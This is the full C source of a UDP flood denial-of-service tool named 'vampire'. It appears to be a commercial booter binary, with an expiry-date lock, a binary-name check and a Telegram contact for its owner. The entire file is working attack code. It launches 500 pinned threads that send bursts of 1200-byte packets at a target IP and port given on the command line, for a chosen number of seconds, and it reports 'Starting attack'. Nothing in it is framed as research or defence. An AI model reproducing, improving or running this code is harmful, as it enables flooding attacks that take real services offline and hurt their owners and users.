#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <string.h>
#include <pthread.h>
#include <errno.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <sched.h>
#include <time.h>
#include <libgen.h>

// ========== CONFIGURATION ==========
#define MAX_THREADS 500
#define PACKET_SIZE 1200
#define BURST 220

// Expiry Date (YYYY, MM, DD)
#define EXPIRATION_YEAR 2025
#define EXPIRATION_MONTH 5
#define EXPIRATION_DAY 22

// ========== GLOBAL VARIABLES ==========
volatile int running = 1;
const char *colors[] = {
    "\033[31m", "\033[32m", "\033[33m",
    "\033[34m", "\033[35m", "\033[36m"
};
int color_count = sizeof(colors) / sizeof(colors[0]);

// ========== STRUCTURE ==========
struct thread_info {
    int thread_id;
    in_addr_t target_ip;
    uint16_t target_port;
    int packet_size;
};

// ========== FUNCTIONS ==========

void display_expiry_message() {
    for (int i = 0; i < 10; i++) {
        system("clear");
        printf("%s╔════════════════════════════════════════════════════════════╗\n", colors[i % color_count]);
        printf("%s║                  BINARY EXPIRED!                          ║\n", colors[i % color_count]);
        printf("%s║    Please contact the owner at:                           ║\n", colors[i % color_count]);
        printf("%s║    Telegram: @Demon_Rocky                                 ║\n", colors[i % color_count]);
        printf("%s╚════════════════════════════════════════════════════════════╝\n", colors[i % color_count]);
        fflush(stdout);
        usleep(300000);
    }
    printf("\033[0m");
}

void display_invalid_binary_message() {
    for (int i = 0; i < 10; i++) {
        system("clear");
        printf("%s╔════════════════════════════════════════════════════════════╗\n", colors[i % color_count]);
        printf("%s║              INVALID BINARY NAME!                         ║\n", colors[i % color_count]);
        printf("%s║    Binary must be named 'vampire'                         ║\n", colors[i % color_count]);
        printf("%s║    Please contact the owner at:                           ║\n", colors[i % color_count]);
        printf("%s║    Telegram: @Demon_Rocky                                 ║\n", colors[i % color_count]);
        printf("%s╚════════════════════════════════════════════════════════════╝\n", colors[i % color_count]);
        fflush(stdout);
        usleep(300000);
    }
    printf("\033[0m");
}

int check_expiry() {
    time_t t = time(NULL);
    struct tm *current = localtime(&t);

    int today = (current->tm_year + 1900) * 10000 +
                (current->tm_mon + 1) * 100 +
                current->tm_mday;
    int expiry = EXPIRATION_YEAR * 10000 +
                 EXPIRATION_MONTH * 100 +
                 EXPIRATION_DAY;

    if (today > expiry) {
        display_expiry_message();
        return 0;
    }
    return 1;
}

int verify_binary_name() {
    char path[1024];
    ssize_t len = readlink("/proc/self/exe", path, sizeof(path) - 1);
    if (len != -1) {
        path[len] = '\0';
        char *binary_name = basename(path);
        if (strcmp(binary_name, "vampire") != 0) {
            display_invalid_binary_message();
            return 0;
        }
        return 1;
    }
    return 0;
}

void *udp_flood(void *arg) {
    struct thread_info *info = (struct thread_info *)arg;

    cpu_set_t cpuset;
    CPU_ZERO(&cpuset);
    CPU_SET(info->thread_id % sysconf(_SC_NPROCESSORS_ONLN), &cpuset);
    pthread_setaffinity_np(pthread_self(), sizeof(cpu_set_t), &cpuset);

    int sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (sock < 0) {
        perror("socket");
        pthread_exit(NULL);
    }

    int sndbuf_size = 1048576;
    setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &sndbuf_size, sizeof(sndbuf_size));

    char packet[PACKET_SIZE];
    memset(packet, 0xFF, sizeof(packet));

    struct sockaddr_in target;
    target.sin_family = AF_INET;
    target.sin_addr.s_addr = info->target_ip;
    target.sin_port = htons(info->target_port);

    while (running) {
        for (int i = 0; i < BURST; i++) {
            ssize_t sent = sendto(sock, packet, info->packet_size, 0, (struct sockaddr *)&target, sizeof(target));
            if (sent < 0) {
                if (errno == EAGAIN || errno == EWOULDBLOCK) {
                    usleep(1000);
                } else {
                    perror("sendto");
                    running = 0;
                    break;
                }
            }
        }
        usleep(10);
    }

    close(sock);
    pthread_exit(NULL);
}

int main(int argc, char *argv[]) {
    if (!check_expiry() || !verify_binary_name()) {
        return 1;
    }

    if (argc != 4) {
        for (int i = 0; i < 10; i++) {
            system("clear");
            printf("%sUsage: %s <IP> <PORT> <TIME>\n", colors[i % color_count], argv[0]);
            fflush(stdout);
            usleep(300000);
        }
        return 1;
    }

    const char *ip_str = argv[1];
    uint16_t port = (uint16_t)atoi(argv[2]);
    int time_sec = atoi(argv[3]);

    if (time_sec <= 0 || port == 0) {
        printf("\033[31mInvalid time or port.\033[0m\n");
        return 1;
    }

    in_addr_t target_ip = inet_addr(ip_str);
    if (target_ip == INADDR_NONE) {
        printf("\033[31mInvalid IP address.\033[0m\n");
        return 1;
    }

    printf("%s[INFO] Starting attack on %s:%d for %d seconds\033[0m\n", colors[1], ip_str, port, time_sec);
    printf("%s[INFO] Using %d threads, packet size %d bytes, burst %d packets\033[0m\n", colors[2], MAX_THREADS, PACKET_SIZE, BURST);

    pthread_t threads[MAX_THREADS];
    struct thread_info infos[MAX_THREADS];

    for (int i = 0; i < MAX_THREADS; i++) {
        infos[i].thread_id = i;
        infos[i].target_ip = target_ip;
        infos[i].target_port = port;
        infos[i].packet_size = PACKET_SIZE;

        if (pthread_create(&threads[i], NULL, udp_flood, &infos[i]) != 0) {
            perror("pthread_create");
            running = 0;
            break;
        }
    }

    sleep(time_sec);
    running = 0;

    for (int i = 0; i < MAX_THREADS; i++) {
        pthread_join(threads[i], NULL);
    }

    for (int i = 0; i < 5; i++) {
        printf("%s[INFO] Attack completed. All threads stopped.\033[0m\n", colors[i % color_count]);
        usleep(300000);
    }

    return 0;
}